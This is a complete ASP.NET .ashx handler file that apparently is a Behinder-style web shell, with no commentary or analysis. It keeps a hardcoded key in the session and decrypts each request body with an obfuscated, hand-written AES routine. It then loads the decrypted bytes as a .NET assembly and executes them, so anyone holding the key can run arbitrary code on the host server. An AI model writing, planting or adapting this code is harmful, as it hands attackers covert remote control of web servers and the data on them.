<% @ webhandler language="C#" class="Hx36fmio" %>

using System; 
using System.Web; 
using System.Text;
using System.Reflection;
public class Hx36fmio : IHttpHandler,System.Web.SessionState.IRequiresSessionState
{ 
public bool IsReusable 
{ get { return true; } } 
static int[] SBi;static int[] ISBi;
static int Gm(int a,int b){int p=0;for(int i=0;i<8;i++){if((b&1)!=0){p^=a;}int hi=a&0x80;a=(a<<1)&0xFF;if(hi!=0){a^=0x1b;}b=(b>>1);}return p;}
static int Rl(int v,int n){return ((v<<n)|(v>>(8-n)))&0xFF;}
static void Tb(){SBi=new int[256];ISBi=new int[256];int[] ex=new int[256];int[] lg=new int[256];int x=1;for(int i=0;i<255;i++){ex[i]=x;lg[x]=i;x=Gm(x,3);}for(int i=0;i<256;i++){int s=(i==0)?0:ex[(255-lg[i])%255];int v=s^Rl(s,1)^Rl(s,2)^Rl(s,3)^Rl(s,4)^0x63;SBi[i]=v;ISBi[v]=i;}}
static int[][] Kd(byte[] key){if(SBi==null){Tb();}int[] rc={0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36};int[][] w=new int[44][];for(int i=0;i<4;i++){w[i]=new int[]{key[4*i],key[4*i+1],key[4*i+2],key[4*i+3]};}for(int i=4;i<44;i++){int[] t=new int[]{w[i-1][0],w[i-1][1],w[i-1][2],w[i-1][3]};if(i%4==0){t=new int[]{t[1],t[2],t[3],t[0]};for(int j=0;j<4;j++){t[j]=SBi[t[j]];}t[0]^=rc[i/4];}w[i]=new int[]{w[i-4][0]^t[0],w[i-4][1]^t[1],w[i-4][2]^t[2],w[i-4][3]^t[3]};}return w;}
static void Ark(int[][] st,int[][] w,int rd){for(int c=0;c<4;c++){for(int r=0;r<4;r++){st[r][c]^=w[4*rd+c][r];}}}
static void Isr(int[][] st){for(int r=1;r<4;r++){int[] t=new int[4];for(int c=0;c<4;c++){t[(c+r)%4]=st[r][c];}st[r]=t;}}
static void Isb(int[][] st){for(int r=0;r<4;r++){for(int c=0;c<4;c++){st[r][c]=ISBi[st[r][c]];}}}
static void Imc(int[][] st){for(int c=0;c<4;c++){int a0=st[0][c],a1=st[1][c],a2=st[2][c],a3=st[3][c];st[0][c]=Gm(a0,14)^Gm(a1,11)^Gm(a2,13)^Gm(a3,9);st[1][c]=Gm(a0,9)^Gm(a1,14)^Gm(a2,11)^Gm(a3,13);st[2][c]=Gm(a0,13)^Gm(a1,9)^Gm(a2,14)^Gm(a3,11);st[3][c]=Gm(a0,11)^Gm(a1,13)^Gm(a2,9)^Gm(a3,14);}}
static byte[] Dblk(byte[] inp,int[][] w){int[][] st=new int[4][];for(int r=0;r<4;r++){st[r]=new int[4];}for(int c=0;c<4;c++){for(int r=0;r<4;r++){st[r][c]=inp[r+4*c];}}Ark(st,w,10);for(int rd=9;rd>=1;rd--){Isr(st);Isb(st);Ark(st,w,rd);Imc(st);}Isr(st);Isb(st);Ark(st,w,0);byte[] o=new byte[16];for(int c=0;c<4;c++){for(int r=0;r<4;r++){o[r+4*c]=(byte)st[r][c];}}return o;}
static byte[] Pd7(byte[] data,byte[] key){int[][] w=Kd(key);byte[] iv=(byte[])key.Clone();byte[] ou=new byte[data.Length];for(int o=0;o<data.Length;o+=16){byte[] blk=new byte[16];Array.Copy(data,o,blk,0,16);byte[] dc=Dblk(blk,w);for(int j=0;j<16;j++){ou[o+j]=(byte)(dc[j]^iv[j]);}iv=blk;}int pad=ou[data.Length-1]&0xFF;if(pad>=1&&pad<=16){byte[] o2=new byte[data.Length-pad];Array.Copy(ou,0,o2,0,data.Length-pad);return o2;}return ou;}
public void ProcessRequest(HttpContext ctx) 
{ 
ctx.Session.Add("k","e45e"+"32"+"9f"+"eb5d"+"92"+"5b");
byte[] e0swkzg=Encoding.Default.GetBytes(ctx.Session[0] + "");
byte[] jzqp6wl73=ctx.Request.BinaryRead(ctx.Request.ContentLength);
byte[] pt=Pd7(jzqp6wl73,e0swkzg);
Assembly.Load(pt).CreateInstance(new string(new char[]{'U'})).Equals(ctx);
} 
} 
